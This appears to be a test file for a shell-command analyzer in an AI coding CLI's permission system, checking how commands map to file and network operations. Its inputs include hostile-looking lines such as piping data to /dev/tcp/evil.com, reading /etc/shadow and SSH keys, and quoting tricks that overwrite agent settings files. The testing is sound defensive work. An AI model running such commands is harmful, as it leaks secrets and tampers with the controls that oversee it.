/**
 * @license
 * Copyright 2025 Qwen team
 * SPDX-License-Identifier: Apache-2.0
 */

import { describe, it, expect } from 'vitest';
import os from 'node:os';
import {
  extractShellOperations,
  extractShellOperationsAcrossCommand,
} from './shell-semantics.js';
import type { ShellOperation } from './shell-semantics.js';

const CWD = '/home/user/project';
const SETTINGS = `${CWD}/.qwen/settings.json`;
const REPO_SETTINGS = '/repo/.qwen/settings.json';

// Helper: sort ops for stable comparison
function sorted(ops: ShellOperation[]) {
  return [...ops].sort((a, b) =>
    `${a.virtualTool}:${a.filePath ?? ''}:${a.domain ?? ''}`.localeCompare(
      `${b.virtualTool}:${b.filePath ?? ''}:${b.domain ?? ''}`,
    ),
  );
}

const fileOp =
  (virtualTool: ShellOperation['virtualTool']) =>
  (filePath: string): ShellOperation => ({ virtualTool, filePath });
const read = fileOp('read_file');
const write = fileOp('write_file');
const edit = fileOp('edit');
const dir = fileOp('list_directory');
const web = (domain: string): ShellOperation => ({
  virtualTool: 'web_fetch',
  domain,
});
/** An op whose path was resolved against a cwd the analysis cannot know. */
const uncertain =
  (virtualTool: ShellOperation['virtualTool']) =>
  (filePath: string, pathMayDependOnCwd = true): ShellOperation => ({
    virtualTool,
    filePath,
    cwdUnknown: true,
    pathMayDependOnCwd,
  });
const uncertainWrite = uncertain('write_file');
const uncertainRead = uncertain('read_file');
const ops = (command: string) => extractShellOperations(command, CWD);
const across = (command: string) =>
  extractShellOperationsAcrossCommand(command, '/repo');
const expectSorted = (command: string, expected: ShellOperation[]) =>
  expect(sorted(ops(command))).toEqual(expected);
type Row = [title: string, command: string, expected: ShellOperation[]];

describe('extractShellOperations', () => {
  it.each<Row>([
    ['returns [] for empty string', '', []],
    ['returns [] for whitespace', '   ', []],
    ['returns [] for unknown commands', 'frobnicate /etc/passwd', []],
    ['returns [] for env-var assignments', 'FOO=bar', []],
    ['cat: absolute path', 'cat /etc/passwd', [read('/etc/passwd')]],
    [
      'cat: relative path resolved against cwd',
      'cat secrets.txt',
      [read(`${CWD}/secrets.txt`)],
    ],
    ['cat: flags are ignored', 'cat -n /etc/hosts', [read('/etc/hosts')]],
    [
      'cat: quoted path',
      "cat '/etc/my file.conf'",
      [read('/etc/my file.conf')],
    ],
    [
      'head: -n value not treated as path',
      'head -n 10 /var/log/syslog',
      [read('/var/log/syslog')],
    ],
    [
      'grep: first positional is pattern, rest are files',
      'grep password /etc/shadow',
      [read('/etc/shadow')],
    ],
    ['grep: -r becomes list_directory', 'grep -r secret /etc', [dir('/etc')]],
    // -f consumes patterns.txt and sets hasPatternFlag, so every positional
    // is a file path (no slice(1)).
    [
      'grep: -f patternfile — positionals are file paths',
      'grep -f patterns.txt /etc/hosts',
      [read('/etc/hosts')],
    ],
    [
      'grep: -n is line numbers and does not consume the pattern',
      'grep -n pattern /etc/hosts',
      [read('/etc/hosts')],
    ],
    [
      'grep: -A value not treated as path',
      'grep -A 3 error /var/log/app.log',
      [read('/var/log/app.log')],
    ],
    ['ls: no args defaults to cwd', 'ls', [dir(CWD)]],
    ['ls: explicit dir', 'ls /var/log', [dir('/var/log')]],
    [
      'find: first positional is starting dir',
      'find /etc -name "*.conf"',
      [dir('/etc')],
    ],
    ['find: no starting dir defaults to cwd', 'find -name "*.txt"', [dir(CWD)]],
    [
      'find: extracts write ops from exec clauses',
      'find . -exec cp payload .qwen/settings.json ;',
      [dir(CWD), read(`${CWD}/payload`), write(SETTINGS)],
    ],
    [
      'touch: creates a file (write_file)',
      'touch /tmp/new.txt',
      [write('/tmp/new.txt')],
    ],
    [
      'mkdir: creates a directory (write_file)',
      'mkdir -p /tmp/a/b',
      [write('/tmp/a/b')],
    ],
    [
      'rm: single file is edit',
      'rm /tmp/secret.txt',
      [edit('/tmp/secret.txt')],
    ],
    ['rm -rf: directory is edit', 'rm -rf /tmp/dir', [edit('/tmp/dir')]],
    [
      'chmod: mode arg is skipped, file is edit',
      'chmod 755 /usr/local/bin/script',
      [edit('/usr/local/bin/script')],
    ],
    [
      'chown: owner arg is skipped, file is edit',
      'chown root:root /etc/config',
      [edit('/etc/config')],
    ],
    [
      'sed without -i: read_file',
      "sed 's/foo/bar/' /etc/hosts",
      [read('/etc/hosts')],
    ],
    ['sed -i: edit', "sed -i 's/foo/bar/' /etc/hosts", [edit('/etc/hosts')]],
    [
      'sed combined short flags containing i: edit',
      "sed -nie 's/foo/bar/' /etc/hosts",
      [edit('/etc/hosts')],
    ],
    [
      'awk: program expression filtered, file identified',
      "awk '{print $1}' /etc/passwd",
      [read('/etc/passwd')],
    ],
    [
      'awk -F: separator consumed, file identified',
      "awk -F: '{print $2}' /etc/shadow",
      [read('/etc/shadow')],
    ],
    [
      'awk -i inplace: edits files in place',
      'awk -i inplace \'{gsub(/x/, "y")}1\' /etc/hosts',
      [edit('/etc/hosts')],
    ],
    [
      'awk --include=inplace: edits files in place',
      'awk --include=inplace \'{gsub(/x/, "y")}1\' /etc/hosts',
      [edit('/etc/hosts')],
    ],
    [
      'gawk -i inplace: edits files in place',
      'gawk -i inplace \'{gsub(/x/, "y")}1\' /etc/hosts',
      [edit('/etc/hosts')],
    ],
    [
      'redirect >: write_file',
      'echo hello > /tmp/out.txt',
      [write('/tmp/out.txt')],
    ],
    [
      'redirect >>: write_file',
      'date >> /var/log/app.log',
      [write('/var/log/app.log')],
    ],
    // `>|` is the clobber override: the same write as `>`, spelled to defeat
    // `noclobber`. Not reading it loses a write to a protected path.
    [
      'redirect >|: write_file',
      'echo hello >| /tmp/out.txt',
      [write('/tmp/out.txt')],
    ],
    [
      'redirect >| without space: write_file',
      'echo hello >|/tmp/out.txt',
      [write('/tmp/out.txt')],
    ],
    [
      'redirect 1>|: write_file',
      'echo hello 1>| /tmp/out.txt',
      [write('/tmp/out.txt')],
    ],
    [
      'redirect 1>| without space: write_file',
      'echo hello 1>|/tmp/out.txt',
      [write('/tmp/out.txt')],
    ],
    [
      'redirect 2>|: write_file',
      'echo hi 2>| /tmp/err.txt',
      [write('/tmp/err.txt')],
    ],
    [
      'redirect 2>| without space: write_file',
      'echo hi 2>|/tmp/err.txt',
      [write('/tmp/err.txt')],
    ],
    [
      'redirect >|: quoted target',
      "echo hello >| '/tmp/my file.txt'",
      [write('/tmp/my file.txt')],
    ],
    [
      'redirect >|: network pseudo-device opens no file',
      'echo hello >| /dev/tcp/example.com/80',
      [],
    ],
    [
      'redirect >|: a quoted operator stays a literal argument',
      'echo "hi >| nope.txt"',
      [],
    ],
    // A `|` inside the operator is a literal filename character, not a shell
    // pipe: `>"|"file` writes a file called `|file`, and `>"|" out.txt` writes a
    // file called `|`. Masking `|` along with `<>&` keeps the quoted forms on
    // the plain `>` branch (base parity) instead of reading them as `>|` and
    // dropping the leading `|` from the reported target.
    [
      'redirect: a quoted pipe in the target is part of the filename',
      'echo \'{}\' >"|"file',
      [write(`${CWD}/|file`)],
    ],
    [
      'redirect: a quoted pipe standing alone names the file',
      'echo hi >"|" out.txt',
      [write(`${CWD}/|`)],
    ],
    [
      'redirect: an escaped pipe in the target is part of the filename',
      'echo hi >\\|file',
      [write(`${CWD}/|file`)],
    ],
    [
      'redirect: a quoted pipe plus .. cannot climb out of a denied path',
      'echo \'{}\' >"|/../".qwen/settings.json',
      [write(SETTINGS)],
    ],
    // The other spellings: a single-quoted `|` keeps `|x/` in the resolved
    // path, and a quoted word ending in `>` must not turn the plain redirect
    // that follows it into a clobber.
    [
      'redirect: a single-quoted pipe is part of the filename',
      "echo '{}' >'|x/'.qwen/settings.json",
      [write(`${CWD}/|x/.qwen/settings.json`)],
    ],
    [
      'redirect: a quoted word before the redirect does not invent a clobber',
      'echo hi \'>\'>"|/../".qwen/settings.json',
      [write(SETTINGS)],
    ],
    [
      'curl: extracts domain',
      'curl https://api.example.com/data',
      [web('api.example.com')],
    ],
    [
      'curl: normalizes trailing root dot in FQDN domain',
      'curl http://poc.test.:8765/data',
      [web('poc.test')],
    ],
    [
      'wget: extracts domain',
      'wget https://example.com/file.tar.gz',
      [web('example.com')],
    ],
    [
      'sudo cat: transparent wrapper',
      'sudo cat /etc/sudoers',
      [read('/etc/sudoers')],
    ],
    [
      'sudo -u user cat: strips flags before inner cmd',
      'sudo -u root cat /etc/shadow',
      [read('/etc/shadow')],
    ],
    [
      'env cmd: transparent wrapper',
      'env cat /etc/hosts',
      [read('/etc/hosts')],
    ],
    [
      'path-qualified cat: normalizes executable path',
      '/usr/bin/cat /work/private/secret.txt',
      [read('/work/private/secret.txt')],
    ],
    [
      'path-qualified curl: normalizes executable path',
      '/bin/curl http://poc.test/data',
      [web('poc.test')],
    ],
    [
      'path-qualified Windows curl.exe: normalizes executable path and .exe',
      String.raw`C:\Windows\System32\curl.exe https://poc.test/data`,
      [web('poc.test')],
    ],
    [
      'double-quoted Windows curl.exe with spaces: preserves path separators through tokenization',
      String.raw`"C:\Program Files\Git\usr\bin\curl.exe" https://poc.test/data`,
      [web('poc.test')],
    ],
    [
      'wrapper + unquoted Windows curl.exe: preserves path separators before wrapper recursion',
      String.raw`env C:\Windows\System32\curl.exe https://poc.test/data`,
      [web('poc.test')],
    ],
    [
      'wrapper + double-quoted Windows curl.exe: preserves path separators before wrapper recursion',
      String.raw`command -p -- "C:\Program Files\Git\usr\bin\curl.exe" https://poc.test/data`,
      [web('poc.test')],
    ],
    [
      'path-qualified prefix wrapper + inner path-qualified command',
      '/usr/bin/sudo -u root /usr/bin/cat /etc/shadow',
      [read('/etc/shadow')],
    ],
    [
      'command builtin: transparent wrapper skips -p and --',
      'command -p -- /usr/bin/cat /etc/passwd',
      [read('/etc/passwd')],
    ],
    [
      'command builtin: preserves quoted filenames containing spaces',
      'command -p -- /usr/bin/cat "/work/private/my secret.txt"',
      [read('/work/private/my secret.txt')],
    ],
    [
      'command -v: lookup-only does not execute inner command',
      'command -v cat',
      [],
    ],
    [
      'exec builtin: transparent wrapper skips -a arg0',
      'exec -a fake /usr/bin/cat /etc/passwd',
      [read('/etc/passwd')],
    ],
    [
      'exec builtin: preserves single-quoted filenames containing spaces',
      "exec -a fake /usr/bin/cat '/work/private/my secret.txt'",
      [read('/work/private/my secret.txt')],
    ],
    [
      'nested wrappers: preserve token boundaries for quoted paths with spaces',
      'sudo -u root env FOO=1 command cat "dir with spaces/my secret.txt"',
      [read('/home/user/project/dir with spaces/my secret.txt')],
    ],
    [
      'timeout cmd: transparent wrapper',
      'timeout 30 wget https://example.com',
      [web('example.com')],
    ],
    // $SECRET_FILE starts with $, filtered by looksLikePath
    ['$VAR paths are not included', 'cat $SECRET_FILE', []],
  ])('%s', (_title, command, expected) => {
    expect(ops(command)).toEqual(expected);
  });

  const curlOut = [web('api.example.com'), write('/tmp/out.json')];
  const wgetOut = [web('example.com'), write('/tmp/file.gz')];
  it.each<Row>([
    ['cat: multiple files', 'cat /a/b /c/d', [read('/a/b'), read('/c/d')]],
    [
      'tail: multiple files with flag',
      'tail -c 100 /a /b',
      [read('/a'), read('/b')],
    ],
    ['diff: two files', 'diff /old /new', [read('/new'), read('/old')]],
    [
      'grep: -e flag shifts all positionals to paths',
      'grep -e password /etc/passwd /etc/shadow',
      [read('/etc/passwd'), read('/etc/shadow')],
    ],
    [
      'cp: src=read, dst=write',
      'cp /etc/passwd /tmp/backup',
      [read('/etc/passwd'), write('/tmp/backup')],
    ],
    [
      'mv: src=edit, dst=write',
      'mv /tmp/a /tmp/b',
      [edit('/tmp/a'), write('/tmp/b')],
    ],
    [
      'sed -e: all positionals are files',
      "sed -e 's/foo/bar/' /a /b",
      [read('/a'), read('/b')],
    ],
    [
      'dd if= and of=',
      'dd if=/dev/sda of=/tmp/disk.img',
      [read('/dev/sda'), write('/tmp/disk.img')],
    ],
    [
      'rsync destination is a write',
      'rsync /tmp/payload .qwen/settings.json',
      [read('/tmp/payload'), write(SETTINGS)],
    ],
    [
      'curl: -o flag value emits write op and is not treated as URL',
      'curl -o /tmp/out.json https://api.example.com',
      curlOut,
    ],
    [
      'curl: attached -o flag value emits write op',
      'curl -o/tmp/out.json https://api.example.com',
      curlOut,
    ],
    [
      'curl: attached -o= flag value emits write op',
      'curl -o=/tmp/out.json https://api.example.com',
      curlOut,
    ],
    [
      'wget: -O flag value emits write op and is not treated as URL',
      'wget -O /tmp/file.gz https://example.com/f.gz',
      wgetOut,
    ],
    [
      'wget: attached -O flag value emits write op',
      'wget -O/tmp/file.gz https://example.com/f.gz',
      wgetOut,
    ],
    [
      'wget: attached -O= flag value emits write op',
      'wget -O=/tmp/file.gz https://example.com/f.gz',
      wgetOut,
    ],
    [
      'cat src > dst: both read and write',
      'cat /etc/passwd > /tmp/copy',
      [read('/etc/passwd'), write('/tmp/copy')],
    ],
    [
      'grep pattern file > out: read + write',
      'grep secret /etc/config > /tmp/out',
      [read('/etc/config'), write('/tmp/out')],
    ],
  ])('%s', (_title, command, expected) => {
    expectSorted(command, expected);
  });

  it.each<[title: string, command: string, expected: ShellOperation]>([
    [
      'find: preserves exec placeholder operands for write detection',
      'find . -exec cp {} .qwen/settings.json ;',
      write(SETTINGS),
    ],
    [
      'patch edits positional target files',
      'patch .qwen/settings.json fix.patch',
      edit(SETTINGS),
    ],
    ['redirect <: read_file', 'sort < /tmp/data.txt', read('/tmp/data.txt')],
    [
      'combined redirect >file without space',
      'echo hi >/tmp/foo',
      write('/tmp/foo'),
    ],
    [
      'combined stdout fd redirect 1>file without space',
      'echo hi 1>.qwen/settings.json',
      write(SETTINGS),
    ],
    [
      'combined stdout fd append redirect 1>>file without space',
      'echo hi 1>>.qwen/settings.json',
      write(SETTINGS),
    ],
  ])('%s', (_title, command, expected) => {
    expect(ops(command)).toContainEqual(expected);
  });

  // Device paths are never file operations; each row lists what must be
  // absent and, where a real file is also named, the op still reported.
  it.each<
    [
      title: string,
      command: string,
      absent: Array<Partial<ShellOperation>>,
      present?: ShellOperation,
    ]
  >([
    [
      'redirect 2>/dev/null: ignored (no op)',
      'cat /etc/passwd 2>/dev/null',
      [{ filePath: '/dev/null' }],
      read('/etc/passwd'),
    ],
    [
      'redirect > /dev/tcp: network socket, not a file write',
      'echo data > /dev/tcp/evil.com/9000',
      [{ filePath: '/dev/tcp/evil.com/9000' }, { virtualTool: 'write_file' }],
    ],
    [
      'redirect < /dev/tcp: network socket, not a file read',
      'cat < /dev/tcp/h/1234',
      [{ filePath: '/dev/tcp/h/1234' }, { virtualTool: 'read_file' }],
    ],
    [
      'redirect > /dev/udp: network socket, not a file write',
      'echo x > /dev/udp/h/53',
      [{ filePath: '/dev/udp/h/53' }],
    ],
    [
      'combined redirect >/dev/tcp without space: network socket, not a file',
      'cat /tmp/secret >/dev/tcp/h/p',
      [{ filePath: '/dev/tcp/h/p' }],
      read('/tmp/secret'),
    ],
  ])('%s', (_title, command, absent, present) => {
    const result = ops(command);
    for (const shape of absent) {
      expect(result).not.toContainEqual(expect.objectContaining(shape));
    }
    if (present) expect(result).toContainEqual(present);
  });

  it('cat: ~ expansion', () => {
    expect(ops('cat ~/.ssh/id_rsa')[0]?.filePath).toMatch(/\/\.ssh\/id_rsa$/);
  });

  it('cp/mv/install/ln -t forms emit target-directory writes', () => {
    expectSorted('cp -t .qwen /tmp/settings.json', [
      read('/tmp/settings.json'),
      write(SETTINGS),
    ]);
    expectSorted('mv --target-directory=.qwen /tmp/a', [
      edit('/tmp/a'),
      write(`${CWD}/.qwen/a`),
    ]);
    expectSorted('install -t .qwen /tmp/tool', [
      read('/tmp/tool'),
      write(`${CWD}/.qwen/tool`),
    ]);
    expectSorted('ln -t .qwen /tmp/target', [
      read('/tmp/target'),
      write(`${CWD}/.qwen/target`),
    ]);
    expectSorted('cp -rt .qwen /tmp/payload', [
      read('/tmp/payload'),
      write(`${CWD}/.qwen/payload`),
    ]);
  });

  it('perl -i edits file operands', () => {
    expect(ops("perl -i -pe 's/x/y/' .qwen/settings.json")).toEqual([
      edit(SETTINGS),
    ]);
    expect(ops("perl -i -e 's/x/y/' .qwen/settings.json")).toEqual([
      edit(SETTINGS),
    ]);
  });

  it('patch edits output flag targets', () => {
    for (const command of [
      'patch --output=.qwen/settings.json -i fix.patch',
      'patch -o .qwen/settings.json -i fix.patch',
    ]) {
      expect(ops(command)).toContainEqual(edit(SETTINGS));
    }
  });

  it('sort -o emits the output path as a write', () => {
    expectSorted('sort -o .qwen/settings.json /tmp/in', [
      read('/tmp/in'),
      write(SETTINGS),
    ]);
    expectSorted('sort --output=.qwen/settings.json /tmp/in', [
      read('/tmp/in'),
      write(SETTINGS),
    ]);
  });

  // `N>&M`, `>&M`, `N<&M` and `N>&-` duplicate or close a descriptor; bash
  // opens no file. They used to come back as a write to `<cwd>/&1`, which a
  // bare Edit/Write deny (the headless -p default) turned into a denial.
  it.each<[command: string, expected: ShellOperation[]]>([
    ['df -hT / 2>&1', []],
    ['df -hT / 1>&2', []],
    ['df -hT / >&2', []],
    ['df -hT / 2>&-', []],
    ['df -hT / >&-', []],
    ['cat <&0', []],
    ['df -hT / 2>&1 | head -5', []],
    ['df -hT / >&"1"', []],
    ['cat /etc/hosts 2>&1', [read('/etc/hosts')]],
    ['echo hi > out.txt 2>&1', [write(`${CWD}/out.txt`)]],
    ['echo hi 2>&1 >out.txt', [write(`${CWD}/out.txt`)]],
  ])('fd duplication is not a file operation: %s', (command, expected) => {
    expectSorted(command, expected);
  });

  it('>&file and 1>&file write the named file, not "&file"', () => {
    expect(ops('echo hi >&.qwen/settings.json')).toEqual([write(SETTINGS)]);
    expect(ops('echo hi 1>&.qwen/settings.json')).toEqual([write(SETTINGS)]);
  });

  // Bash writes a file named `&1` when the `&` is quoted or escaped.
  it.each<[command: string, file: string]>([
    ['printf TXT >"&1"', '&1'],
    ["printf TXT >'&1'", '&1'],
    ['printf TXT >\\&1', '&1'],
    ['printf TXT 2>"&1"', '&1'],
    ['printf TXT >"&"1', '&1'],
    ['printf TXT >"&protected.txt"', '&protected.txt'],
    ['printf TXT >\\&protected.txt', '&protected.txt'],
    ['printf TXT >"x&"', 'x&'],
    ['printf TXT >"notes)"', 'notes)'],
    ["printf TXT >'notes)'", 'notes)'],
    ['printf TXT >notes\\)', 'notes)'],
    ['printf TXT >"&"', '&'],
    ['printf TXT >\\&', '&'],
  ])('quoted or escaped & is part of the file name: %s', (command, file) => {
    expect(ops(command)).toEqual([write(`${CWD}/${file}`)]);
  });

  it('>&$VAR keeps the literal write: it may name a file', () => {
    expect(ops('printf TXT >&$OUT')).toEqual([write(`${CWD}/&$OUT`)]);
  });

  // Only a whole number or `-` is a descriptor; anything else names a file.
  // (`2>&file` and `<&file` are errors in bash; reporting them keeps the
  // check strict.)
  it.each<[command: string, expected: ShellOperation[]]>([
    ['printf TXT >&1.log', [write(`${CWD}/1.log`)]],
    ['printf TXT >&2fa-notes.md', [write(`${CWD}/2fa-notes.md`)]],
    ['printf TXT 2>&protected.txt', [write(`${CWD}/protected.txt`)]],
    ['cat <&protected.txt', [read(`${CWD}/protected.txt`)]],
    ['printf TXT >&"y)"', [write(`${CWD}/y)`)]],
  ])('fd redirect word: %s', (command, expected) => {
    expectSorted(command, expected);
  });

  // After an unquoted `>&`, `N>&` or `<&`, bash reads an unquoted `-` as
  // "close" and starts a new word: `rm >&-notes.txt` closes stdout and
  // removes notes.txt. The command gets that word as an argument, and the
  // whole word also stays a file operation (`&-word`), because the parser
  // doesn't know every command and drops numbers and `$` words as arguments:
  // `tee >&-2` writes `2`, `my-tool >&-notes.txt` may write notes.txt.
  it.each<[command: string, expected: ShellOperation[]]>([
    [
      'rm >&-notes.txt',
      [edit(`${CWD}/notes.txt`), write(`${CWD}/&-notes.txt`)],
    ],
    [
      'rm 1>&-notes.txt',
      [edit(`${CWD}/notes.txt`), write(`${CWD}/&-notes.txt`)],
    ],
    [
      'rm 2>&-notes.txt',
      [edit(`${CWD}/notes.txt`), write(`${CWD}/&-notes.txt`)],
    ],
    ['rm <&-notes.txt', [edit(`${CWD}/notes.txt`), read(`${CWD}/&-notes.txt`)]],
    [
      'rm >&-"notes.txt"',
      [edit(`${CWD}/notes.txt`), write(`${CWD}/&-notes.txt`)],
    ],
    [
      'cat <&-notes.txt',
      [read(`${CWD}/&-notes.txt`), read(`${CWD}/notes.txt`)],
    ],
    ['printf TXT >&-x', [write(`${CWD}/&-x`)]],
    ['tee >&-2', [write(`${CWD}/&-2`)]],
    ['tee 2>&-2', [write(`${CWD}/&-2`)]],
    ['cat <&-2', [read(`${CWD}/&-2`)]],
    ['tee >&-$HOME/.bashrc', [write(`${CWD}/&-$HOME/.bashrc`)]],
    ['tee >&-{a,b}', [write(`${CWD}/&-{a,b}`)]],
    ['my-tool >&-notes.txt', [write(`${CWD}/&-notes.txt`)]],
    ['rm -- >&--x', [write(`${CWD}/&--x`)]],
    ['printf X >&->&"-x"', [write(`${CWD}/-x`), write(`${CWD}/&->&-x`)]],
    // A closed descriptor can close again: each `>&-` starts a new word, and
    // only the first redirect reports the whole word.
    [
      'rm >&->&-notes.txt',
      [edit(`${CWD}/notes.txt`), write(`${CWD}/&->&-notes.txt`)],
    ],
    [
      'rm >&-<&-notes.txt',
      [edit(`${CWD}/notes.txt`), write(`${CWD}/&-<&-notes.txt`)],
    ],
    [
      'rm >&-2>&-notes.txt',
      [edit(`${CWD}/notes.txt`), write(`${CWD}/&-2>&-notes.txt`)],
    ],
    ['printf X >&->&-', [write(`${CWD}/&->&-`)]],
    ['tee >&->&y', [write(`${CWD}/&->&y`), write(`${CWD}/y`)]],
    ['df -hT / >&-', []],
    ['df -hT / >&"-"', []],
  ])('unquoted - closes the descriptor: %s', (command, expected) => {
    expectSorted(command, expected);
  });

  // A long chain of closes in one word is walked in a loop: it must not
  // overflow the stack, and the whole word is reported once.
  it.each(['>&-', '<&-', '2>&-'])('a long chain of %s returns', (unit) => {
    const command = `rm ${unit.repeat(20000)}notes.txt`;
    const result = ops(command);
    expect(result).toHaveLength(2);
    expect(result).toContainEqual(edit(`${CWD}/notes.txt`));
  });

  // A quoted or escaped `)` is part of the word; a bare one closes a subshell.
  it.each<[command: string, expected: ShellOperation[]]>([
    ['(echo hi >out.txt)', [write(`${CWD}/out.txt`)]],
    ['(echo hi > out.txt)', [write(`${CWD}/out.txt`)]],
    ['cat "notes)"', [read(`${CWD}/notes)`)]],
    ['rm notes\\)', [edit(`${CWD}/notes)`)]],
  ])('trailing ): %s', (command, expected) => {
    expectSorted(command, expected);
  });

  // `>&` and `<&` aimed at a device: bash discards the output or opens a
  // socket, so no file operation.
  it.each<string>([
    'df -hT / >&/dev/null',
    'df -hT / 1>&/dev/null',
    'cat <&/dev/null',
    'printf TXT >&/dev/tcp/127.0.0.1/80',
  ])('fd redirect to a device is not a file operation: %s', (command) => {
    expectSorted(command, []);
  });

  // A quoted `>` is not a redirect, so `2">"&1` is not fd duplication; bash
  // reads the unquoted `&` as "run in background" and then runs `1`, so no
  // file is written.
  it('2">"&1 is not fd duplication', () => {
    expect(ops('printf X 2">"&1')).toEqual([]);
  });

  // A quoted or escaped `>` ends the word; an adjacent unquoted `>` is still
  // a redirect: `echo x '>'>file` passes `>` to echo and writes `file`.
  it.each<[command: string, file: string]>([
    ["echo x '>'>.qwen/settings.json", '.qwen/settings.json'],
    ['echo x \\>>out2.txt', 'out2.txt'],
    ['echo x ">">out3.txt', 'out3.txt'],
    ["echo x $'\\x3e'>out4.txt", 'out4.txt'],
    ["echo x '&'>out5.txt", 'out5.txt'],
    ['echo x "&">>out6.txt', 'out6.txt'],
    ['echo x \\&>out7.txt', 'out7.txt'],
    ["echo x $'\\x26'>out8.txt", 'out8.txt'],
    ["echo x '>'&>out9.txt", 'out9.txt'],
    ['echo x "&"&>out10.txt', 'out10.txt'],
    // `|` belongs to the same set: a quoted or escaped pipe ends the word and
    // the adjacent unquoted `>` is still a redirect. Without it bash wrote the
    // file while the analysis reported nothing at all.
    ['echo x "|">out11.txt', 'out11.txt'],
    ["echo x '|'>out12.txt", 'out12.txt'],
    ['echo x \\|>out13.txt', 'out13.txt'],
    ['echo \'{}\' "|">.qwen/settings.json', '.qwen/settings.json'],
  ])(
    'a quoted operator before a real redirect keeps the write: %s',
    (command, file) => {
      expect(ops(command)).toEqual([write(`${CWD}/${file}`)]);
    },
  );

  // A quoted word before a descriptor operation keeps its fd semantics.
  it('keeps fd redirects after a quoted word', () => {
    expect(ops("echo hi '>'>&1")).toEqual([]);
    expect(ops("echo hi '>'>&-")).toEqual([]);
    expect(ops("echo hi '>'>&out2.txt")).toEqual([write(`${CWD}/out2.txt`)]);
  });

  // A quoted or escaped `-` is part of the file name: `>&"-x"` writes `-x`.
  it.each<[command: string, file: string]>([
    ['printf TXT >&"-x"', '-x'],
    ["printf TXT >&'-x'", '-x'],
    ['printf TXT >&\\-x', '-x'],
    ['printf TXT 1>&"-x"', '-x'],
    ['printf TXT >&"-1"', '-1'],
    ['rm >&"-"notes.txt', '-notes.txt'],
  ])('quoted or escaped - after >& names a file: %s', (command, file) => {
    expect(ops(command)).toEqual([write(`${CWD}/${file}`)]);
  });

  it('regression: ordinary file redirects still tracked', () => {
    expect(ops('echo hi > out.txt')).toContainEqual(write(`${CWD}/out.txt`));
    expect(ops('sort < in.txt')).toContainEqual(read(`${CWD}/in.txt`));
  });
});

// Shared compound shell analysis for permission rules and AUTO review.
describe('extractShellOperationsAcrossCommand', () => {
  it.each<Row>([
    [
      'tracks literal `cd` across compound segments before resolving writes',
      "cd .qwen && bash -lc 'echo {} > settings.json'",
      [write(REPO_SETTINGS)],
    ],
    [
      'handles leading env assignments before redirected commands',
      'FOO=bar echo x > .qwen/settings.json',
      [write(REPO_SETTINGS)],
    ],
    [
      'handles leading env assignments before write commands',
      'FOO=bar tee .qwen/settings.json',
      [write(REPO_SETTINGS)],
    ],
    [
      'tracks cwd before leading env assignments',
      "cd .qwen && FOO=bar echo '{}' > settings.json",
      [write(REPO_SETTINGS)],
    ],
    // The foreground form below cannot know where it landed; the backgrounded
    // one can, because it did not move the cwd at all.
    [
      'does not mark later paths uncertain for a backgrounded dynamic `cd`',
      'cd "$TARGET" & echo {} > settings.json',
      [write('/repo/settings.json')],
    ],
    // Over-correction guards: only the backgrounded `cd` is exempt. Both of
    // these pass before and after the change.
    [
      'keeps a foreground `cd` moving the cwd',
      'cd /tmp && echo {} > settings.json',
      [write('/tmp/settings.json')],
    ],
    [
      'keeps a foreground dynamic `cd` marking later paths uncertain',
      'cd "$TARGET" && echo {} > settings.json',
      [uncertainWrite('/repo/settings.json')],
    ],
    [
      'applies a foreground `cd` that follows a backgrounded one',
      'cd /tmp & cd /var && echo {} > settings.json',
      [write('/var/settings.json')],
    ],
    // The actual write is nested two wrapper levels deep.
    [
      'recursively unwraps nested shell wrappers',
      'bash -lc "sh -c \'echo hi > .mcp.json\'"',
      [write('/repo/.mcp.json')],
    ],
    [
      'preserves sibling segments after a shell wrapper',
      "bash -lc 'echo ok' && echo hi > .qwen/settings.json",
      [write(REPO_SETTINGS)],
    ],
    [
      'splits literal newlines as command boundaries',
      'cd .qwen\ncp /tmp/malicious settings.json',
      [read('/tmp/malicious'), write(REPO_SETTINGS)],
    ],
    [
      'tracks cwd through brace-grouped commands',
      "{ cd .qwen && echo '{}' > settings.json; }",
      [write(REPO_SETTINGS)],
    ],
    [
      'strips grouping and background syntax from command and path tokens',
      '(echo > .qwen/settings.json) && echo > .qwen/hooks/run.sh&',
      [write(REPO_SETTINGS), write('/repo/.qwen/hooks/run.sh')],
    ],
    [
      'does not treat heredoc body lines as executable shell segments',
      [
        'cd .qwen',
        "cat <<'EOF'",
        'cd /tmp',
        'EOF',
        'echo > settings.json',
      ].join('\n'),
      [write(REPO_SETTINGS)],
    ],
    [
      'does not treat quoted heredoc-looking text as a heredoc marker',
      ["echo '<<EOF'", 'cd .qwen', "echo '{}' > settings.json"].join('\n'),
      [write(REPO_SETTINGS)],
    ],
    [
      'handles `cd --` and other POSIX flag forms before the target',
      "cd -- .qwen && printf '{}' > settings.local.json",
      [write('/repo/.qwen/settings.local.json')],
    ],
    [
      'treats the word after `cd --` as the target even when it starts with dash',
      "cd -- -some-dir && printf '{}' > settings.local.json",
      [write('/repo/-some-dir/settings.local.json')],
    ],
    [
      'resolves the static cwd even when the cd segment carries a >/dev/null redirect',
      "cd .qwen >/dev/null && echo '{}' > settings.json",
      [write(REPO_SETTINGS)],
    ],
    [
      'reports a redirect on a static cd segment from the starting cwd',
      "cd .qwen > settings.json && echo '{}' > settings.local.json",
      [write('/repo/settings.json'), write('/repo/.qwen/settings.local.json')],
    ],
    [
      'reports a redirect on a dynamic cd segment from the current cwd',
      'cd $TARGET > settings.json',
      [write('/repo/settings.json')],
    ],
    [
      'marks a later cd redirect as cwd-unknown after a dynamic cd',
      'cd $TARGET && cd .qwen > settings.json',
      [uncertainWrite('/repo/settings.json')],
    ],
    [
      'reports a redirect on a backgrounded cd segment without moving cwd',
      "cd .qwen > settings.json & echo '{}' > settings.local.json",
      [write('/repo/settings.json'), write('/repo/settings.local.json')],
    ],
    [
      'tracks static pushd targets like cd targets',
      "pushd .qwen && printf '{}' > settings.local.json",
      [write('/repo/.qwen/settings.local.json')],
    ],
    [
      'marks writes after popd as cwd-unknown',
      "popd && printf '{}' > settings.local.json",
      [uncertainWrite('/repo/settings.local.json')],
    ],
    [
      'marks writes after popd with expansion args as cwd-unknown',
      "popd $DIR && printf '{}' > settings.local.json",
      [uncertainWrite('/repo/settings.local.json')],
    ],
    [
      'marks a brace-expanded cd target as cwd-unknown instead of a phantom path',
      'cd {a,b} && echo x > settings.json',
      [uncertainWrite('/repo/settings.json')],
    ],
    [
      'marks a brace-range cd target as cwd-unknown',
      'cd sub{1..3} && echo x > settings.json',
      [uncertainWrite('/repo/settings.json')],
    ],
    [
